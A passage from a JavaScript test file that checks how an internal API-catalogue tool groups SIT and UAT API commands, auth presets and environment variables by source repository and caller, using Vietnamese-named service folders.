    const rebuiltJson = JSON.parse(buildJsonObjectBody(jsonParsed.rows))
    assert.deepEqual(rebuiltJson, { year: 2026, active: true, note: null, tags: ['a', 'b'], name: 'CDT' })
  }
})

test('buildPodApiSourceTree partitions all 136 SIT APIs cleanly by src and by caller without losing items', () => {
  const sitCommands = SEED_API_COMMANDS.filter((c) => c.envId === 'sit')
  const sitPresets = SEED_TOKEN_PRESETS.filter((p) => p.envId === 'sit')
  const presetMap = new Map(sitPresets.map((p) => [p.id, p]))

  // 1. source mode
  const srcTree = buildPodApiSourceTree(sitCommands, 'source', presetMap)
  const totalSrcItems = srcTree.reduce((sum, n) => sum + n.totalCount, 0)
  assert.equal(totalSrcItems, sitCommands.length)

  const srcIds = srcTree.map((n) => n.id)
  for (const repo of [
    'qldmtc',
    'qldmtc-fe',
    'qldtxdcb',
    'qldtxdcb-fe',
    'qlksgtc',
    'qlksgtc-fe',
    'qlnvkhsk',
    'qlnvkhsk-fe',
    'iam-be',
    'fis',
    'qlvb',
    'qldthd',
    'qlcb',
    'qlts',
    'dmdc-khv',
    'platform',
  ]) {
    assert.ok(srcIds.includes(repo), `Expected source node "${repo}" in tree`)
  }

  const qldmtcNode = srcTree.find((n) => n.id === 'qldmtc')
  assert.ok(qldmtcNode)
  const subLabels = qldmtcNode.subFolders.map((s) => s.label)
  for (const expected of ['Bidding', 'External', 'FIS', 'Integration', 'QLVB', 'Health & Actuator']) {
    assert.ok(subLabels.includes(expected), `Expected qldmtc sub-folder "${expected}"`)
  }
  const biddingSub = qldmtcNode.subFolders.find((s) => s.label === 'Bidding')
  assert.ok(biddingSub?.items.some((leaf) => leaf.cleanTitle === 'Nhóm khoản mục CP'))

  // 2. caller mode
  const callerTree = buildPodApiSourceTree(sitCommands, 'caller', presetMap)
  const totalCallerItems = callerTree.reduce((sum, n) => sum + n.totalCount, 0)
  assert.equal(totalCallerItems, sitCommands.length)

  const ksgCaller = callerTree.find((n) => n.id === 'qlksgtc')
  assert.ok(ksgCaller, 'Expected qlksgtc caller node')
  const ksgToDtxdcb = ksgCaller.subFolders.find((s) => s.label === 'Gọi sang QLDTXDCB')
  assert.ok(ksgToDtxdcb, 'Expected qlksgtc -> Gọi sang QLDTXDCB sub-folder')
  assert.ok(
    ksgToDtxdcb.items.some((leaf) => leaf.cleanTitle.includes('Kỳ dự toán sửa chữa')),
    'Expected KSG -> DTXDCB repair estimate periods API',
  )
  assert.ok(ksgCaller.subFolders.some((s) => s.label === 'Gọi sang QLDMTC'))

  // 3. auth presets tree
  const authTree = buildAuthPresetSourceTree(sitPresets)
  const totalAuth = authTree.reduce((sum, n) => sum + n.presets.length, 0)
  assert.equal(totalAuth, sitPresets.length)
  const countById = Object.fromEntries(authTree.map((n) => [n.id, n.presets.length]))
  assert.equal(countById.qldmtc, 6)
  assert.equal(countById.qlksgtc, 6)
  assert.equal(countById.qldtxdcb, 4)
  assert.equal(countById.qlnvkhsk, 3)
  assert.equal(countById.qlts, 3)
  assert.equal(countById.qldthd, 1)
})

test('podEnvVariables pairs SIT/UAT vars, expands active aliases, finds twins, and counts references', () => {
  const pairs = buildLogicalEnvPairs(SEED_SHARED_ENV)
  assert.equal(pairs.length * 2, SEED_SHARED_ENV.length)

  const qldthdPair = pairs.find((p) => p.baseKey === 'QLDTHD_K8S_URL')
  assert.ok(qldthdPair)
  assert.equal(qldthdPair.hasDiff, true)
  assert.equal(qldthdPair.sourceId, 'qldthd')

  const fisPartner = pairs.find((p) => p.baseKey === 'FIS_PARTNER_URL')
  assert.ok(fisPartner)
  assert.equal(fisPartner.hasDiff, true)
  assert.equal(fisPartner.sourceId, 'fis')

  const ingress = pairs.find((p) => p.baseKey === 'CDT_INGRESS')
  assert.ok(ingress)
  assert.equal(ingress.hasDiff, true)
  assert.equal(ingress.sourceId, 'platform')

  const sitExpanded = expandSharedEnvWithActiveAliases(SEED_SHARED_ENV, 'sit')
  const sitAlias = sitExpanded.find((e) => e.key === 'QLDTHD_K8S_URL')
  assert.ok(sitAlias?.value.endsWith('/qldthd-be'))

  const uatExpanded = expandSharedEnvWithActiveAliases(SEED_SHARED_ENV, 'uat')
  const uatAlias = uatExpanded.find((e) => e.key === 'QLDTHD_K8S_URL')
  assert.ok(uatAlias?.value.endsWith('/qldthd'))

  const sitCmd = SEED_API_COMMANDS.find((c) => c.id === 'cdt_sit_dtxdcb_ext_repair_periods')
  const uatTwin = findEnvTwinCommand(sitCmd, 'uat', SEED_API_COMMANDS)
  assert.equal(uatTwin?.id, 'cdt_uat_dtxdcb_ext_repair_periods')

  const sitPreset = SEED_TOKEN_PRESETS.find((p) => p.id === 'preset_sit_ksgtc_dtxdcb')
  const uatPresetTwin = findEnvTwinPreset(sitPreset, 'uat', SEED_TOKEN_PRESETS)
  assert.equal(uatPresetTwin?.id, 'preset_uat_ksgtc_dtxdcb')

  const refs = countEnvVarReferences(SEED_API_COMMANDS)
  assert.ok((refs.get('QLDTXDCB_K8S_URL_SIT')?.length ?? 0) >= 5)
})
